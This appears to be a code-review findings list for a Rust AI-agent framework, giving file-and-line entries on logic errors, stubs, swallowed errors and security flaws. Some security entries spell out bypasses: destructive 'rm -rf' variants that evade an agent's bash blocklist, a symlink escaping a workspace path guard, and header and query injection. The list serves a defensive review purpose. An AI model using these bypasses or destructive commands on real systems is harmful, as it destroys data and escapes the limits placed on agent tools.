- [1885](src/eval/runner.rs:1885) **logic-error**: After the first pass enforces `max_beliefs_per_session` and skips a belief because its session already hit the cap, this second fallback pass re-considers the exact same ranked list and adds that same skipped belief anyway (it only checks 'already chosen', not the per-session cap), so whenever the diverse first pass d…

### `src/external_connectors.rs`

- [201](src/external_connectors.rs:201) **logic-error**: This CSV parser splits every line on a bare `,` with no quote/escape handling, but `PostgresCliConnector` feeds it output from `COPY (...) TO STDOUT WITH CSV HEADER`, which quotes any field containing a comma or quote per RFC4180/psql CSV rules; any text column with an embedded comma will silently shift values into th…

### `src/federation/server.rs`

- [120](src/federation/server.rs:120) **misleading**: Per-edge accept/reject status is derived purely from the request index being less than the total imported count, assuming the first N requested edges (in submission order) are exactly the ones `import_remote_edges` accepted; if any edge in the middle of the batch is rejected (duplicate/conflict) while a later one is a…

### `src/federation/state_sync.rs`

- [129](src/federation/state_sync.rs:129) **logic-error**: The "digest" used for anti-entropy comparison only hashes item counts and the tick, never actual content, so two peers with identical counts but different underlying beliefs/skills/trust data will show zero diffs and never sync — defeating the stated purpose of detecting and reconciling state divergence.

### `src/federation/trust.rs`

- [145](src/federation/trust.rs:145) **dead-code**: This function's doc comment claims "This is called by the CorrelationMonitor when bid correlation is too high," but it has zero callers anywhere in the crate; the actual re-specialization path is the separate, differently-implemented `CorrelationMonitor::apply_respec` in consensus.rs, called from conductor.rs — so thi…

### `src/gateways/telegram.rs`

- [197](src/gateways/telegram.rs:197) **dead-code**: escape_markdown is never called from any production path (only from its own unit test), even though send_message/send_reply default to ParseMode::MarkdownV2 and send raw, unescaped content; any message containing MarkdownV2 special characters (very common in LLM output: `.`, `-`, `!`, parentheses) will fail to parse o…

### `src/harness/approval.rs`

- [101](src/harness/approval.rs:101) **concurrency**: decide() (and evaluate_or_queue()) does a full load-mutate-save cycle on the JSON file with no locking; two concurrent calls (e.g. deciding two different approval keys at once) can both load the same pre-update snapshot and the second save silently overwrites the first, losing an approval/deny decision for a store exp…

### `src/harness/beads_ledger.rs`

- [351](src/harness/beads_ledger.rs:351) **logic-error**: work_queue() treats a bead's own "blocks" edge the same as its "depends_on" edge, i.e. it marks a bead that BLOCKS another bead as itself being blocked_by that other bead — the opposite of the conventional meaning of a "blocks" edge (source blocks target, not source blocked-by target) — which is consistent with the sa…

### `src/harness/beads_viewer.rs`

- [81](src/harness/beads_viewer.rs:81) **misleading**: triage() maps over work_queue()'s list (sorted by a different, simpler readiness_score) and computes a new `score` per item via score_bead() that adds a blocking_boost of up to 0.5, but never re-sorts the output by that new score, so the returned Vec is not actually sorted by the score it reports; next_action() then b…
- [180](src/harness/beads_viewer.rs:180) **logic-error**: For a "depends_on" edge (from=X depends_on to=Y) crediting `edge.to` as the bottleneck is correct (Y blocks X), but the same formula is applied to "blocks" edges (from=X blocks to=Y), where conventionally X is the blocker and Y is blocked — so for "blocks" edges the code reports Y as the bottleneck and X as blocked, i…
- [266](src/harness/beads_viewer.rs:266) **logic-error**: graph_insight() inserts every edge's raw target_id into the `connected` set even when that id does not correspond to any bead actually present in `beads` (e.g. a depends_on edge to a not-yet-hydrated bead); this can inflate connected.len() past the true number of connected real beads, causing `beads.len().saturating_s…

### `src/harness/calendar.rs`

- [114](src/harness/calendar.rs:114) **swallowed-error**: list_events collapses every failure mode (HTTP error status, network error, JSON parse failure) into the same empty Vec that a legitimate "no upcoming events" response would produce, so callers cannot distinguish an auth/network failure from an actually-empty calendar.
- [277](src/harness/calendar.rs:277) **swallowed-error**: search_events has the identical error-swallowing pattern as list_events: any transport error or non-2xx response is silently converted to an empty result list indistinguishable from a true no-match search.
- [338](src/harness/calendar.rs:338) **stub-or-fake**: parse_event maps every other Google Calendar field from the API response but hardcodes reminders to empty instead of reading `item["reminders"]`, so events fetched via list_events/search_events always report no reminders even though create_event/event_to_json fully support writing them.

### `src/harness/cc_orchestrator.rs`

- [266](src/harness/cc_orchestrator.rs:266) **logic-error**: review_pairs generates index pairs sized against cfg.agents.len(), but the second index (si) is then used to index into `drafts`, which is a compacted subsequence that omits any agent whose draft errored. When at least one draft fails while >=2 succeed, reviewers end up paired with the wrong subject drafts instead of …

### `src/harness/communication_drafting.rs`

- [96](src/harness/communication_drafting.rs:96) **dead-code**: CommunicationDrafter and every type in this file are never constructed or referenced anywhere in the repo (src/, crates/, tests/, benches/) outside this file's own unit tests, despite the module doc claiming it 'produces structured communications across channels'.

### `src/harness/data_comparison.rs`

- [140](src/harness/data_comparison.rs:140) **stub-or-fake**: RowComparison.missing_rows/extra_rows are hardcoded to 0 regardless of the actual expected/actual row-count difference, so any consumer reading these specific fields (as opposed to the separate expected_rows/actual_rows) will always see zero missing/extra rows even when row counts differ substantially.
- [197](src/harness/data_comparison.rs:197) **logic-error**: Unlike row_score, which clamps its ratio with `.min(1.0)`, col_score has no such clamp, so when missing+extra columns exceed expected_columns.len() (e.g. a mostly-different schema), col_score goes negative and can pull the documented '0.0-1.0' similarity_score below 0.

### `src/harness/deontic_policies.rs`

- [138](src/harness/deontic_policies.rs:138) **security**: Any matching waiver unconditionally grants permission and short-circuits before prohibitions are even considered, with no comparison of the waiver's own priority against the prohibition's priority and no regard for the selected ConflictResolution strategy. A single low-priority (or mistakenly registered) waiver theref…
- [157](src/harness/deontic_policies.rs:157) **copy-paste**: ConflictResolution::MostSpecific is documented as picking the 'most specific subject/action match' but its arm is byte-identical to HighestPriority (line 160) — it never inspects subject/action specificity at all, so the two strategies behave identically despite claiming different semantics.

### `src/harness/document_creation.rs`

- [395](src/harness/document_creation.rs:395) **stub-or-fake**: blocks_to_requests has no match arm for DocumentBlock::Table, so any table block silently produces zero batchUpdate requests — the table simply vanishes from the document with no error, even though Table is a fully-defined, documented block type.

### `src/harness/easy_connectors.rs`

- [29](src/harness/easy_connectors.rs:29) **dead-code**: ConnectConfig/SourceConfig/resolve_source and the rest of this file are never referenced anywhere else in the repository outside the file's own tests, making the entire 'one-config-file onboarding' feature unreachable from the actual application.

### `src/harness/email_management.rs`

- [483](src/harness/email_management.rs:483) **security**: To/Cc/Bcc/Subject are interpolated into the raw RFC 5322 header block with no CRLF/newline sanitization; a subject or address containing an embedded newline (plausible if populated from LLM-generated or externally-derived text, e.g. an auto-reply subject) can inject additional headers or split the message. There is no…

### `src/harness/eval_grader.rs`

- [252](src/harness/eval_grader.rs:252) **logic-error**: extract_table_names only extracts FROM-clause table names if a newline or ')' appears somewhere after FROM; ordinary single-line SQL with no trailing clause terminator (e.g. this module's own test fixture "SELECT status, COUNT(*) FROM users GROUP BY status") has neither, so zero tables are extracted and the 0.3-weight…

### `src/harness/experiment_gate.rs`

- [118](src/harness/experiment_gate.rs:118) **logic-error**: When upsert() updates an existing entry's filter_value, it never updates self.value_index (built only at insert time), so lookup_by_value(new_value) misses the entry while lookup_by_value(old_value) still incorrectly returns it. No test exercises lookup_by_value after an update, so this stale-index bug is uncaught.

### `src/harness/external_integrations.rs`

- [235](src/harness/external_integrations.rs:235) **security**: The Drive API `q` query embeds `query` inside single quotes using only URL-percent-encoding (urlencoding::encode), which protects the URL but not the Drive query-language syntax; a query containing a literal `'` (decoded server-side) can break out of the quoted string and inject arbitrary Drive query clauses.

### `src/harness/permissions.rs`

- [314](src/harness/permissions.rs:314) **logic-error**: PermissionSet::intersect() treats an empty allowed_hosts/readable_env (documented as "all allowed") as a literal empty set when filtering, so intersecting an unrestricted side with a restricted side always collapses the result back to empty ("all allowed") instead of narrowing to the restricted list — the opposite of …

### `src/harness/purity.rs`

- [161](src/harness/purity.rs:161) **misleading**: mutation_count() is documented as "the number of mutations performed", but record_action() marks allowed:true for every successfully verified action including pure reads ("read", "ls", "grep"), so this counts all recorded actions, not mutations; the module's own test wasm_sandbox_allows_read asserts mutation_count()==…

### `src/harness/query_patterns.rs`

- [253](src/harness/query_patterns.rs:253) **logic-error**: This advancement formula is supposed to move search_start just past the just-extracted table name, but it actually jumps to (roughly) the end of the whole remaining query string, so any JOIN clause after the first one in a multi-join query is silently skipped; verified by simulating the exact slicing logic against a t…

### `src/harness/scheduler.rs`

- [48](src/harness/scheduler.rs:48) **concurrency**: The dedup guard is presence-in-a-shared-`HashSet`, not a token tied to a specific loop instance: if `cancel(id)` is called and `spawn_interval(id, ...)` is called again immediately, the new call re-inserts `id` before the old loop's still-pending tick re-checks `locks.contains(&id)` (line 41), so the old loop sees the…

### `src/harness/thread_workspace.rs`

- [178](src/harness/thread_workspace.rs:178) **logic-error**: Unlike the equivalent walker in `seb.rs` (`resolved_scope_path`, which loops up through every missing ancestor), this only canonicalizes the immediate parent; if a tool asks to write a new file under a not-yet-existing intermediate directory (e.g. `new_subdir/file.txt`), `parent.canonicalize()` fails because that pare…

### `src/harness/tool_program.rs`

- [291](src/harness/tool_program.rs:291) **logic-error**: The effect-precedence lattice is incomplete: once `total_effect` becomes `FileModification`, any later `DatabaseMutation` (or `NetworkRequest`) step falls into the `(FileModification, _) => FileModification` arm and is masked, even though `DatabaseMutation` is treated as irreversible two lines below (`rollback_availab…

### `src/hnsw_index.rs`

- [186](src/hnsw_index.rs:186) **logic-error**: The stopping condition compares the candidate's similarity against the MAX similarity already found, so the search halts as soon as it meets anything worse than its current best match; the correct best-first stopping rule needs the MIN (worst) of the kept results, since exploration should continue while a candidate co…

### `src/honcho/context_packer.rs`

- [117](src/honcho/context_packer.rs:117) **misleading**: render() is documented as producing 'the full context ... for injection into a system prompt' but never reads self.messages, the recent-conversation block the builder spends up to 40% of the token budget packing, so a caller using render() as intended would silently drop all conversation history. No current call site …

### `src/honcho/inference_worker.rs`

- [157](src/honcho/inference_worker.rs:157) **stub-or-fake**: The preceding comment calls this a 'zero-length embedding (placeholder)', but the code actually builds a 768-length vector of zeros, and every peer's EntitySummary entry gets the identical vector. Any embedding-similarity search over the EntitySummary network (documented elsewhere as 'searchable via RRF recall') there…

### `src/honcho/session_visibility.rs`

- [115](src/honcho/session_visibility.rs:115) **logic-error**: add_private_channel restricts observer to seeing only allowed_senders, and restricts each sender to seeing the other senders plus observer — but neither observer nor any sender is ever added to their own allowed set, so under can_see, no participant in a 'private channel' can see their own previously-sent messages onc…

### `src/hyper_stigmergy.rs`

- [2196](src/hyper_stigmergy.rs:2196) **dead-code**: tune_threshold only records a rolling window of edge density into adaptive_config.history; it never reads AdaptiveConfig::target_edge_density (default 2.5, not referenced anywhere else in the repo) or adjusts decay_rate or any other parameter. Despite the function name and the 'AdaptiveConfig' type, no adaptation ever…
- [3754](src/hyper_stigmergy.rs:3754) **logic-error**: A new belief is merged into an existing one whenever ANY single shared word longer than 3 characters appears in both texts and the two texts are roughly the same length — one common word like 'agent' or 'system' is enough to trigger a match. Two unrelated beliefs of similar length can therefore have their confidence b…
- [4149](src/hyper_stigmergy.rs:4149) **stub-or-fake**: The doc/comments claim the skill is 'stored in the world's skill collection', but the function only drops the parameter — nothing is written to self.skill_bank or anywhere else, so any caller believing they integrated a skill loses it silently. The function currently has zero callers anywhere in the repo, so the misle…

### `src/investigation_tools.rs`

- [559](src/investigation_tools.rs:559) **stub-or-fake**: ListFilesHandler ignores the path/recursive arguments entirely and returns a constant string instead of any real directory listing.
- [609](src/investigation_tools.rs:609) **stub-or-fake**: SearchFilesHandler never searches the workspace; it just echoes the pattern back as if a search had run.
- [617](src/investigation_tools.rs:617) **stub-or-fake**: RepoMapHandler never traverses the workspace; it fabricates a success message referencing the requested depth with no actual map.
- [714](src/investigation_tools.rs:714) **stub-or-fake**: CheckShellBgHandler cannot report real status because RunShellBgHandler never tracked any job; it always claims to have 'checked' a job that was never started.
- [725](src/investigation_tools.rs:725) **stub-or-fake**: KillShellBgHandler reports a job as killed even though no job registry or process exists to kill; it is a no-op presented as success.
- [784](src/investigation_tools.rs:784) **stub-or-fake**: ListArtifactsHandler ignores subtask_id and returns a constant string instead of any real artifact listing.
- [795](src/investigation_tools.rs:795) **stub-or-fake**: ReadArtifactHandler never resolves or reads any stored artifact content; it echoes the id back as if content were retrieved.

### `src/lcm/mod.rs`

- [901](src/lcm/mod.rs:901) **logic-error**: active_tokens is the entire pre-compaction active-window token count (archived nodes plus the kept-recent tail that is NOT touched), so subtracting only pointer_tokens hugely overstates real savings instead of using the actual archived-vs-pointer delta; this value is logged verbatim in main.rs as the compaction 'saved…

### `src/lcm/operators.rs`

- [348](src/lcm/operators.rs:348) **stub-or-fake**: TaskDelegation::delegate is the core recursion-guarded delegation primitive but never spawns a sub-agent or runs the task (see the 'In real implementation' comment at line 343); it only toggles a depth counter and always returns a fixed Ok(TaskResult { output: Value::Null, .. }).
- [446](src/lcm/operators.rs:446) **stub-or-fake**: ParallelTasks::run_task discards the TaskSpec and never runs anything, always returning an empty TaskResult; ParallelTasks is unreferenced anywhere else in the crate, so this stub is currently silent dead scaffolding rather than a live bug, but it would silently no-op if wired up.

### `src/llm/client.rs`

- [2172](src/llm/client.rs:2172) **logic-error**: Ollama's non-streaming `/api/chat` response does carry `prompt_eval_count`/`eval_count` (streaming.rs's `ollama_ndjson_events` correctly extracts the same fields), so the comment above this line ('Ollama doesn't provide token counts in the same format') is false and every non-streaming `chat()` call through Ollama rep…

### `src/main.rs`

- [373](src/main.rs:373) **logic-error**: is_prompt_injection_like() treats any message containing the ordinary word "ptsd" as a jailbreak/prompt-injection attempt; a legitimate user mentioning PTSD (e.g. asking a mental-health-adjacent question) will have build_grounded_context() return empty and the agent-roster brief suppressed (call sites at lines 3127 an…
- [1292](src/main.rs:1292) **logic-error**: The spawned task computes a freshly re-evaluated confidence per belief but never writes it back into `self.world.beliefs[idx].confidence` (it only `println!`s a status line); since main() enters raw mode + an alternate screen (crossterm EnterAlternateScreen), this stdout/stderr output is also not visibly shown to the …
- [4957](src/main.rs:4957) **logic-error**: The substrings "write", "fix", and "file" are common in everyday, non-coding requests (e.g. "write a haiku", "fix my schedule", "file this later"); any such message is misclassified as a coding task, which switches the system prompt to the Coder persona and disables the DSPy Socratic chat pipeline (`use_dspy_chat = !i…
- [8634](src/main.rs:8634) **swallowed-error**: Unlike nearly every other RooDB write in this file (which logs failures via eprintln!), a failed council-claim insert here is silently discarded with no logging, so a broken audit/evidence trail for council decisions is indistinguishable from a healthy one.
- [9375](src/main.rs:9375) **swallowed-error**: When evaluate_synthesis() itself fails (network/LLM error), confidence defaults to 0.65; since the CouncilSynthesis handler treats confidence<0.5 as a Negative experience (triggering role-prompt reoptimization) and >=0.5 as Positive, an evaluator outage is silently recorded as a moderately confident success. The same …
- [11461](src/main.rs:11461) **swallowed-error**: A query failure that occurs after a successful RooDB connection is silently converted to an empty `Vec` by `unwrap_or_default()`, then that empty result overwrites the shared `recent_skill_evidence` cache at line 11463, permanently discarding the last-known-good fallback data. The HTTP response still reports `"source"…
- [11488](src/main.rs:11488) **swallowed-error**: Same pattern as `handle_skill_evidence`: a reward-log query error is swallowed by `unwrap_or_default()` and the empty result overwrites the `recent_rewards` cache at line 11490, destroying the last-known-good fallback while the response falsely reports `"source": "roodb"`.

### `src/metrics_dks_ext.rs`

- [257](src/metrics_dks_ext.rs:257) **misleading**: The doc comment above claims mean_stability() computes "the DKS formula: r / (d + ε) - 1", but the function simply returns average_persistence unmodified, never implementing that formula. This value is fed into real decision-credit weighting in batch_runner.rs (`config.weights.dks_mean_stability * stability`), so the …
- [293](src/metrics_dks_ext.rs:293) **misleading**: The comment directly above states "Each entity deposits ~0.25 edges per tick" but the constant actually used is 2.5, a 10x mismatch. The whole function is also a fabricated estimate (`size * avg_edges_per_entity * saturation`) rather than a real count of stigmergic edges deposited, yet it is recorded as `dks_stigmergi…
- [323](src/metrics_dks_ext.rs:323) **dead-code**: Despite its name and being called every tick from batch_runner.rs, update_stigmergic_edges() never updates any edge: the feedback-loop fitness_modulator it computes (lines 315-319) is discarded immediately, so the function's only real effect is recording an observation for adaptive-coupling learning.

### `src/mirofish.rs`

- [1534](src/mirofish.rs:1534) **swallowed-error**: Disk-write failures when persisting prediction history are silently discarded; the identical pattern repeats at store_analysis (1552), record_outcome (1562), and bootstrap_synthetic (1647). A failing save is treated as success in-memory, so backtesting/calibration history can be silently lost with no error surfaced to…
- [1645](src/mirofish.rs:1645) **stub-or-fake**: bootstrap_synthetic() permanently mixes fabricated prediction records (fixed 0.62 base accuracy, hash-derived confidence) into the same `records` vec that compute_calibration() reads, with no field distinguishing synthetic from real outcomes. Real confidence recalibration is therefore computed against made-up data whe…
- [1842](src/mirofish.rs:1842) **logic-error**: Prediction IDs are derived only from a whole-second Unix timestamp, so two calls to analyze_with_template within the same second produce the same ID. record_outcome() later resolves by `r.id == prediction_id` via `.find()`, so a collision would silently attach the outcome to the wrong (first-matching) prediction recor…

### `src/navigation/indexer.rs`

- [239](src/navigation/indexer.rs:239) **logic-error**: When there are fewer parseable units than requested topics, fit() returns early leaving `centroids` empty, but find_closest_centroid's default `best_idx = 0` still causes assign_topic() to label every unit topic 0 in build_topics(). The resulting `self.topics` list stays empty (topic_count() == 0) while units_by_topic…
- [420](src/navigation/indexer.rs:420) **stub-or-fake**: extract_keywords_from_centroid returns the single hardcoded literal "topic" for every centroid regardless of content, so get_topic_keywords()/topic browsing can never actually distinguish one discovered topic from another despite being wired into the real indexing pipeline via build_topics().

### `src/ollama_client.rs`

- [1081](src/ollama_client.rs:1081) **misleading**: generate()'s local-Ollama success path hardcodes provider_finished: true with no check of any completion marker from the response, whereas the parallel chat() path (line 1217) explicitly derives provider_finished from response.final_data.is_some(). Given the LlmResult doc comment states provider_finished is 'True only…

### `src/onboard.rs`

- [572](src/onboard.rs:572) **copy-paste**: Unlike the parallel logic in store_extracted_beliefs (lines 364-372), which only converts a "preference" belief into an avoid pattern when its content contains negative language (don't/avoid/never/not), this ingest_file loop converts EVERY "preference"-categorized belief into an avoid pattern unconditionally, so a pos…

### `src/optimize_anything/evaluator.rs`

- [172](src/optimize_anything/evaluator.rs:172) **swallowed-error**: When a sub-evaluator fails (e.g. Ollama unreachable, timeout), CompositeEvaluator discards the error entirely and adds the weight to total_weight without adding anything to total_score, which silently drags the composite score down as if that evaluator had scored 0 — indistinguishable from a genuine low score, and the…

### `src/optimize_anything/proposer.rs`

- [12](src/optimize_anything/proposer.rs:12) **dead-code**: LLMProposer stores a `temperature` field and exposes `with_temperature()` (lines 25-28) to configure it, but none of the three request builders (propose_improvement line 63, propose_seed line 98, propose_with_reflection line 148) call `.options(...)` to pass it into the ChatMessageRequest, so the configured temperatur…

### `src/ouroboros_compat/phase3_council_bridge.rs`

- [87](src/ouroboros_compat/phase3_council_bridge.rs:87) **swallowed-error**: ProposedAction.actor_id is a free-text String (used elsewhere as "creator", "not-creator", "agent" in phase1_policy.rs tests), so any non-numeric actor id silently collapses to CouncilProposal's numeric actor id 0, merging distinct actors' identity in council proposals without any error or warning.

### `src/outcome_inference.rs`

- [103](src/outcome_inference.rs:103) **dead-code**: SignalKind::SameRoleReuse and SignalKind::DomainActivity are scored in infer_from_signals (lines 464-467 and 472-475, contributing +0.4 and +0.15 respectively) but grep confirms no code anywhere in src/ ever constructs these variants — none of record_task_submitted/record_role_query/record_task_resubmission/record_bra…

### `src/paperclip/capability.rs`

- [144](src/paperclip/capability.rs:144) **logic-error**: Unlike health_score() just below it, which explicitly treats total_invocations == 0 as healthy ('Assume healthy until proven otherwise', returns 1.0), meets_target() has no such guard: reliability() returns 0.0 for a never-invoked capability, so 0.0 >= target.reliability (default 0.95) is false and every freshly-regis…

### `src/paperclip/intelligence.rs`

- [637](src/paperclip/intelligence.rs:637) **logic-error**: This counter is bumped unconditionally before checking whether goal_id exists in self.goals; handle_stale_goal reaches here for Company-OS 'unlinked goal' ids from scan_world (snapshot.unlinked_goal_ids) that were never inserted into the local goal map, so escalate_goal no-ops but still inflates stats.escalations and …

### `src/persistence/mod.rs`

- [726](src/persistence/mod.rs:726) **swallowed-error**: list_council_decisions silently turns a JSON parse failure on decision/participants into Value::Null instead of surfacing it via the anyhow ? used everywhere else in this file, hiding corruption in an audit-relevant governance record. Every other row-conversion helper in this file (belief/skill/experience/prediction/w…

### `src/personal/business_pack.rs`

- [390](src/personal/business_pack.rs:390) **logic-error**: MAX_TOTAL_INJECTED_BYTES is enforced only in the loaded_knowledge_text loop just below; this policy-excerpts loop appends every chunk unconditionally with only a per-file 48KB cap, so a pack with many policy_files has no aggregate size limit even though the constant's name and the trailing '(Injection caps: ... total …
- [435](src/personal/business_pack.rs:435) **concurrency**: render_prompt_addon is sync and, for every persona extra_file, blocks on std::fs::File::open/read_to_end on every call, yet it is invoked from async handlers (enhanced_agent.rs process_with_council / process_with_skills) once per turn — unlike policy/knowledge files, which are read once via the async read_capped in lo…

### `src/personal/enhanced_agent.rs`

- [392](src/personal/enhanced_agent.rs:392) **copy-paste**: This Company-OS "hide from prompt" list references a tool name that does not exist anywhere in the tool registry (the real tool is "rlm_trajectory", which the parallel runtime block at line 2878 correctly names), so the exclusion is a silent no-op. "rlm_trajectory" plus the browser tools blocked at runtime (browser_us…
- [2578](src/personal/enhanced_agent.rs:2578) **swallowed-error**: The result of executing the synthetic finalize_response call for the operator-meta-intent shortcut is discarded; if the tool call fails (validation error, registry error), the function still marks finalize_response as executed and returns the hardcoded reply with confidence 0.9 as if it had succeeded.
- [2604](src/personal/enhanced_agent.rs:2604) **swallowed-error**: Same pattern as line 2578 for the collaborative-planning-intent shortcut: the finalize_response execution result is discarded and success is assumed unconditionally.

### `src/personal/gateway.rs`

- [238](src/personal/gateway.rs:238) **dead-code**: slack_token/slack_signing_secret (line 239) are never read anywhere in Gateway::start()/send() or elsewhere in the repo, so configuring them silently does nothing even though Platform::Slack exists as a first-class enum variant, which can mislead an operator into believing Slack messaging is wired up.

### `src/personal/heartbeat.rs`

- [340](src/personal/heartbeat.rs:340) **logic-error**: to_markdown() never serializes `last_run` for routines or cron jobs, and parse()/the default constructors always set last_run: None; since maybe_run_heartbeat_tick() calls Heartbeat::load() fresh every tick instead of caching the struct on the agent, every routine's IntervalMinutes throttle (30/60/1440 min) is defeate…

### `src/personal/integrated_agent.rs`

- [548](src/personal/integrated_agent.rs:548) **stub-or-fake**: `_fed_client` is bound with an underscore (unused) and neither the 'sync' nor 'query' branch calls any FederationClient method; both report canned success text ('initiated', 'Querying peer nodes...') at confidence 0.9 even though no federation action actually occurred.

### `src/personal/md_hygiene.rs`

- [617](src/personal/md_hygiene.rs:617) **logic-error**: Every FileHygieneResult pushed throughout run_hygiene_inner hardcodes `bytes_saved: 0` (lines 493,522,538,550,575,588,601) instead of computing `bytes_before as i64 - bytes_after as i64`, so this sum — and the HygieneReport.bytes_saved field the doc comment describes as 'Positive = bytes saved' — is always 0 even when…

### `src/personal/persona.rs`

- [113](src/personal/persona.rs:113) **stub-or-fake**: Persona::parse only recovers `name` and `identity` from SOUL.md; voice, capabilities, and values are always reset to defaults/empty regardless of what was previously saved via `to_soul_md`, so any custom voice/capabilities/values chosen at bootstrap silently reverts on the next load.

### `src/pi_ai_compat/mod.rs`

- [343](src/pi_ai_compat/mod.rs:343) **logic-error**: When a single line contains both `<think>` and `</think>` (e.g. `"foo <think>x</think> bar"`), only the first branch fires: the literal `</think>` text and everything after it on that line get appended into `thinking` verbatim, and `in_thinking` is never reset to false, so all subsequent lines are incorrectly swallowe…

### `src/pi_tools.rs`

- [522](src/pi_tools.rs:522) **security**: The 'dangerous command' guard is a literal 5-item substring blocklist trivially bypassed by e.g. `rm -rf /*`, double-spaced `rm -rf /`, `sudo rm -rf /`, or any other destructive command not in the list, while PiBashTool otherwise executes arbitrary bash — this gives a false sense of safety rather than real protection.

### `src/prolog_engine.rs`

- [182](src/prolog_engine.rs:182) **magic-constant**: Per-agent classification uses jw > 0.7 to emit the high_jw_agent fact, but the aggregate high_jw_count fact two lines later (line 201) uses jw > 0.6 for the same 'high JW' concept, so named_query("high_jw_agents") and anything relying on high_jw_count disagree on which agents qualify as high-JW.
- [1123](src/prolog_engine.rs:1123) **stub-or-fake**: novelty_above(Threshold) ignores its threshold argument and always succeeds ('Always true for now'), so the seeded 'Novelty Gradient Following' skill (skill.rs, novelty_above(0.5)) is always reported applicable regardless of the mutation's actual novelty score.
- [1179](src/prolog_engine.rs:1179) **stub-or-fake**: context_contains(Pattern) never inspects the pattern or the current context and always succeeds, so distilled skills gated on a learned context pattern (skill.rs uses cond("context_contains", [pattern])) are treated as applicable in every context, not just the one they were learned from.
- [1184](src/prolog_engine.rs:1184) **stub-or-fake**: mutation_type_is(Type) ignores Type and always succeeds, so task-specific skills learned for one mutation type (skill.rs cond("mutation_type_is", [mutation_type])) are reported applicable for every mutation type, defeating the per-mutation-type specialization the skill distillation was meant to produce.

### `src/reasoning_braid.rs`

- [373](src/reasoning_braid.rs:373) **dead-code**: The JW-economy braid queries (high_jw_agents, low_jw_agents, jw_economy_health, part of STANDARD_BRAIDS) match no named arm here and fall into this catch-all, so they are appended to topology_findings instead of the dedicated jw_findings field (declared at line 75), which stays permanently empty and is never rendered;…

### `src/rlm.rs`

- [716](src/rlm.rs:716) **logic-error**: architect_handler/catalyst_handler hardcode Role::Architect/Role::Catalyst when calling llm_driven_tool_dispatch (lines 771, 789), so routing Critic and Explorer here silently runs Architect's/Catalyst's tool prompt and heuristics instead of Critic's unsafe-code grep or Explorer's find-*.rs dispatch defined in heurist…
- [822](src/rlm.rs:822) **stub-or-fake**: Nothing in EmbeddingCache::get/insert increments a hit/miss counter, and RLM has no such fields at all, yet save_state() persists embedding_cache_hits/misses as hardcoded 0, so this RLMState metric is permanently fake regardless of actual cache activity.

### `src/rlm_v2/llm_bridge.rs`

- [112](src/rlm_v2/llm_bridge.rs:112) **misleading**: The comment claims FIFO eviction, but entries.keys().next() on a std HashMap has no relation to insertion order, so the entry removed when the cache is full is effectively arbitrary; a hot, just-cached query can be evicted while a stale one survives.

### `src/rlm_v2/runtime.rs`

- [412](src/rlm_v2/runtime.rs:412) **swallowed-error**: Failed sub-query results are dropped with no logging and no error surfaced to the caller, so a partial or total sub-query failure is indistinguishable from 'no relevant sub-answers found'.
- [432](src/rlm_v2/runtime.rs:432) **stub-or-fake**: Every persisted ToolResultSnapshot gets the hardcoded literal name 'tool' instead of the actual tool invoked, making any per-tool analysis of the saved trajectory meaningless.
- [466](src/rlm_v2/runtime.rs:466) **misleading**: The field is named response_preview and documented as '(truncated) LLM response', but it actually stores the Debug-formatted parsed RlmAction rather than the raw LLM text, misleading anyone reading the persisted trajectory.

### `src/scenario_simulator.rs`

- [124](src/scenario_simulator.rs:124) **misleading**: The module doc ('Runs multiple scenario branches in parallel') and this comment both claim parallel execution, but the loop below awaits simulate_branch sequentially for each variant, so N branches take roughly N times the latency of one instead of running concurrently.

### `src/scheduler/gardening.rs`

- [176](src/scheduler/gardening.rs:176) **stub-or-fake**: The preceding comment admits 'This would trigger index optimization in a full implementation', but the handler does nothing and unconditionally reports success.

### `src/skill.rs`

- [1453](src/skill.rs:1453) **logic-error**: failure_contexts is drawn from the whole-batch failed_experiences parameter rather than experiences specific to the skill currently being evaluated, so every underperforming skill in the loop gets tagged with the same first global failure context rather than one correlated with its own failures.

### `src/skill_markdown.rs`

- [160](src/skill_markdown.rs:160) **swallowed-error**: Any SKILL.md that fails to summarize (bad YAML front matter, invalid Agent-Skills `name`, I/O error) is silently dropped from the catalog here with no log line; from_roots only tracing::warn!s merge_root's own directory-scan errors, so a broken skill just vanishes with zero diagnostic for whoever authored it.

### `src/team_api.rs`

- [684](src/team_api.rs:684) **misleading**: GET /api/v1/campaigns/:id/patterns takes a campaign id in the route (bound as the deliberately-unused `_campaign_id` at line 671) but extract_dream_patterns() takes no id and returns patterns aggregated across every campaign in the tenant's store, so the endpoint's own URL shape implies per-campaign scoping it never p…

### `src/tenant.rs`

- [339](src/tenant.rs:339) **logic-error**: delete_tenant already removed the tenant from the in-memory cache and tenants map (lines 325-334) before this fallible disk step and before persist_tenants() writes tenants.json; if remove_dir_all or persist_tenants fails and the `?` returns early, the tenant is gone from the live registry but tenants.json on disk sti…

### `src/tools/api_tools.rs`

- [446](src/tools/api_tools.rs:446) **misleading**: Any schema `type` this match doesn't enumerate — most notably the very common JSON-Schema keyword `"integer"` — falls through to `true`, so a field declared `{"type":"integer"}` is reported valid for any JSON value at all, including a string or an object; `json_validate` can therefore report "JSON is valid against sch…

### `src/tools/browser_tools.rs`

- [1213](src/tools/browser_tools.rs:1213) **logic-error**: text.len() (byte length) is reported as "chars_total" and used as the truncation bound for a byte-index slice of a UTF-8 String; if max_chars lands in the middle of a multi-byte character (any non-ASCII page text) this slice panics, and even when it doesn't panic the reported "chars_total" is a byte count mislabeled a…

### `src/tools/calculation_tools.rs`

- [599](src/tools/calculation_tools.rs:599) **copy-paste**: Hasher::finish() is a &self accessor that does not mutate state, so calling it twice on the same hasher without an intervening write returns the identical u64 both times, making the two halves of the "sha256" output byte-for-byte identical rather than two distinct pieces of hash material. This compounds the already-fa…

### `src/tools/coding_primitives_tools.rs`

- [37](src/tools/coding_primitives_tools.rs:37) **security**: The guard only rejects absolute paths and literal ".." path components textually; it never canonicalizes or checks for symlinks, so a symlink planted inside the workspace (e.g. "link -> /etc") lets edit_preview_create/edit_resolve_apply read or write outside the intended tree despite passing this check.

### `src/tools/company_os_tools.rs`

- [363](src/tools/company_os_tools.rs:363) **swallowed-error**: When the sidecar dependency probe subprocess spawns fine but times out (or fails to spawn, fails to wait, exits non-zero, or returns non-JSON — the same pattern repeats at lines 302, 328, 348, 383, 398), the tool still returns ToolOutput::success with only a nested `probe_ok:false`/`unavailable_reason` field to signal…
- [575](src/tools/company_os_tools.rs:575) **swallowed-error**: The `unavailable` closure is invoked when the beads workspace is missing or `br list --json` itself fails to spawn/run/parse (line 589-592), i.e. an actual operational failure of the read-only insight tool, yet it always returns ToolOutput::success with `available:false` buried in the metadata/payload instead of a fai…
